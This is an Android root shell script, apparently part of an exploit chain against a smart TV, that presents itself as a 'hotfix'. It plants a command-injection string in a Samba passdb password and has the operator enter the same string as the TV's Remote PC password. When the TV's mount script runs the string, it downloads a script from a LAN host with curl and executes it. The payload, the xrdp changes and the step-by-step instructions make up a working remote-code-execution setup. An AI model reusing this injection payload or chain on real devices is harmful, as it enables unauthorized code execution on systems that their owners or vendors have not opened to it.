#!/system/bin/sh
# Glass Home — CIFS trigger hotfix (run via: adb shell su -c "sh /sdcard/hotfix_cifs.sh")
# Fixes three issues preventing mount.smb.sh from firing on the TV:
#   1. Samba passdb password → upstream-proven ${IFS} format (no spaces, no pipe)
#   2. xrdp rdpdr=true → enables chansrv (upstream requires it running)
#   3. Restart affected services
# After running this, the TV's Remote PC password must ALSO be changed to:
#   $(/usr/bin/curl${IFS}http://192.168.0.139:18080/d${IFS}>/tmp/x$$)$(.${IFS}/tmp/x$$)
# No `set -e`: this is a best-effort restart/patch sequence. Several steps are
# expected to return non-zero in normal operation (e.g. the chansrv pidof below
# before the TV connects, or smbpasswd -a when 'tv' already exists), and aborting
# on the first of those would skip the service restarts and the verification.
# Critical steps check their own result explicitly.

ROOT=/data/local/tmp/alpine
export PATH=/system/bin:/system/xbin:/sbin

if ! command -v chroot >/dev/null 2>&1; then
    echo "ERROR: 'chroot' not found on PATH ($PATH). This script needs it to enter $ROOT." >&2
    exit 1
fi
if [ ! -x "$ROOT/bin/busybox" ] && [ ! -d "$ROOT/etc" ]; then
    echo "ERROR: Alpine chroot not found at $ROOT. Run setup_frameo.sh first." >&2
    exit 1
fi

echo "=== CIFS Trigger Hotfix ==="

echo "[1/5] Updating Samba passdb password for 'tv' to match upstream payload format"
SMB_PW='$(/usr/bin/curl${IFS}http://192.168.0.139:18080/d${IFS}>/tmp/x$$)$(.${IFS}/tmp/x$$)'
if printf '%s\n%s\n' "$SMB_PW" "$SMB_PW" | chroot "$ROOT" /usr/bin/smbpasswd -L -s -a tv; then
    echo "  passdb updated"
else
    echo "  WARNING: smbpasswd returned non-zero (user may already exist); continuing" >&2
fi

echo "[2/5] Enabling rdpdr in xrdp.ini (required for chansrv)"
if grep -q '^rdpdr=false' "$ROOT/etc/xrdp/xrdp.ini"; then
    chroot "$ROOT" /bin/sed -i 's/^rdpdr=false/rdpdr=true/' /etc/xrdp/xrdp.ini
    echo "  rdpdr=true set"
else
    echo "  rdpdr already true or not found"
fi

echo "[3/5] Stopping xrdp services for clean restart"
chroot "$ROOT" /bin/sh -c "export PATH=/usr/sbin:/usr/bin:/sbin:/bin; killall xrdp xrdp-sesman xrdp-chansrv Xorg 2>/dev/null || true"
sleep 2

echo "[4/5] Restarting xrdp-sesman + xrdp (chansrv will auto-start with rdpdr=true)"
chroot "$ROOT" /bin/sh -c "export PATH=/usr/sbin:/usr/bin:/sbin:/bin; mkdir -p /var/run/xrdp /tmp/.xrdp; rm -f /var/run/xrdp/sesman.socket /var/run/xrdp/xrdp-sesman.pid; setsid xrdp-sesman --nodaemon </dev/null >/var/log/xrdp-sesman-out.log 2>&1 &"
sleep 2
chroot "$ROOT" /bin/sh -c "export PATH=/usr/sbin:/usr/bin:/sbin:/bin; setsid xrdp --nodaemon </dev/null >/var/log/xrdp-out.log 2>&1 &"
sleep 2

echo "[5/5] Reloading Samba config"
chroot "$ROOT" /bin/sh -c "export PATH=/usr/sbin:/usr/bin:/sbin:/bin; smbcontrol smbd reload-config 2>/dev/null || killall -HUP smbd 2>/dev/null || true"
sleep 1

echo ""
echo "=== Verification ==="
SAMBA_OK="NO"; XRDP_OK="NO"; CHANSRV="NOT YET"
netstat -ltn 2>/dev/null | grep -q ":445 " && SAMBA_OK="YES"
netstat -ltn 2>/dev/null | grep -q ":3389 " && XRDP_OK="YES"
chroot "$ROOT" /bin/sh -c "pidof xrdp-chansrv >/dev/null 2>&1" && CHANSRV="YES"
echo "Samba (445):        $SAMBA_OK"
echo "xrdp (3389):        $XRDP_OK"
echo "xrdp-chansrv:       $CHANSRV (starts when TV connects via RDP)"
echo ""
echo "Samba passdb check:"
chroot "$ROOT" /bin/sh -c "export PATH=/usr/sbin:/usr/bin:/sbin:/bin; pdbedit -L -v tv 2>/dev/null | head -5" || echo "  (pdbedit not available, password was set via smbpasswd)"
echo ""
echo "=== DONE ==="
echo "NOW: Change the TV's Remote PC password to:"
echo '  $(/usr/bin/curl${IFS}http://192.168.0.139:18080/d${IFS}>/tmp/x$$)$(.${IFS}/tmp/x$$)'
echo "Make sure 'Remember credentials' is ON."
echo "Then: Connect → top toolbar → Shared Folder → click TIZ0WN"
